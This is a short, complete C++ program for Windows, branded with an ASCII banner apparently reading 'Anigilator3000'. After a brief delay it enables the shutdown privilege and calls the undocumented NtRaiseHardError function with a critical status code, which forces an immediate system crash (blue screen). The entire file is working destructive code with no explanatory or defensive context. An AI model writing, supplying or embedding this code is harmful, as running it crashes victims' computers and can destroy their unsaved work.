#include <windows.h>
#include <iostream>
#include <cstdlib>
#include <thread>
#include <chrono>

int main() {

std::cout << R"(
   _____         .__       .__.__          __              ________ _______  _______  _______   
  /  _  \   ____ |__| ____ |__|  | _____ _/  |_  __________\_____  \\   _  \ \   _  \ \   _  \  
 /  /_\  \ /    \|  |/ ___\|  |  | \__  \\   __\/  _ \_  __ \_(__  </  /_\  \/  /_\  \/  /_\  \ 
/    |    \   |  \  / /_/  >  |  |__/ __ \|  | (  <_> )  | \/       \  \_/   \  \_/   \  \_/   \
\____|__  /___|  /__\___  /|__|____(____  /__|  \____/|__| /______  /\_____  /\_____  /\_____  /
        \/     \/  /_____/              \/                        \/       \/       \/       \/  
)" << std::endl;

std::this_thread::sleep_for(std::chrono::seconds(2));

    typedef NTSTATUS(NTAPI* pNtRaiseHardError)(NTSTATUS, ULONG, ULONG, PULONG_PTR, ULONG, PULONG);
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    pNtRaiseHardError NtRaiseHardError = (pNtRaiseHardError)GetProcAddress(ntdll, "NtRaiseHardError");

    HANDLE hToken;
    OpenProcessToken(GetCurrentProcess(), TOKEN_ADJUST_PRIVILEGES | TOKEN_QUERY, &hToken);
    
    TOKEN_PRIVILEGES tp;

    LookupPrivilegeValueW(NULL, L"SeShutdownPrivilege", &tp.Privileges[0].Luid);
    tp.PrivilegeCount = 1;
    tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
    AdjustTokenPrivileges(hToken, FALSE, &tp, 0, NULL, NULL);
    CloseHandle(hToken);

    ULONG_PTR args[] = { 0xDEADBEEF, 0xC0FFEE };
    ULONG resp;
    NtRaiseHardError(0xC000021A, 2, 0, args, 6, &resp);

    return 0;
}